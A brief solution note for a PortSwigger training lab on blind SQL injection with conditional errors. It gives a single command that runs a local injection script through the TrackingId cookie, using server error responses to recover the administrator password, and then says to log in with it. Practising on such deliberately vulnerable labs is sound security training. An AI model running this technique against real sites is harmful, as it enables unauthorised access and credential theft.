# Blind SQL injection with conditional errors

https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors

## Exploit

1. python -m lib.sqli.blind_bool <lab-url> --path / --cookie TrackingId --probe error --true-status 500
2. Log in as administrator with the recovered password to solve the lab.
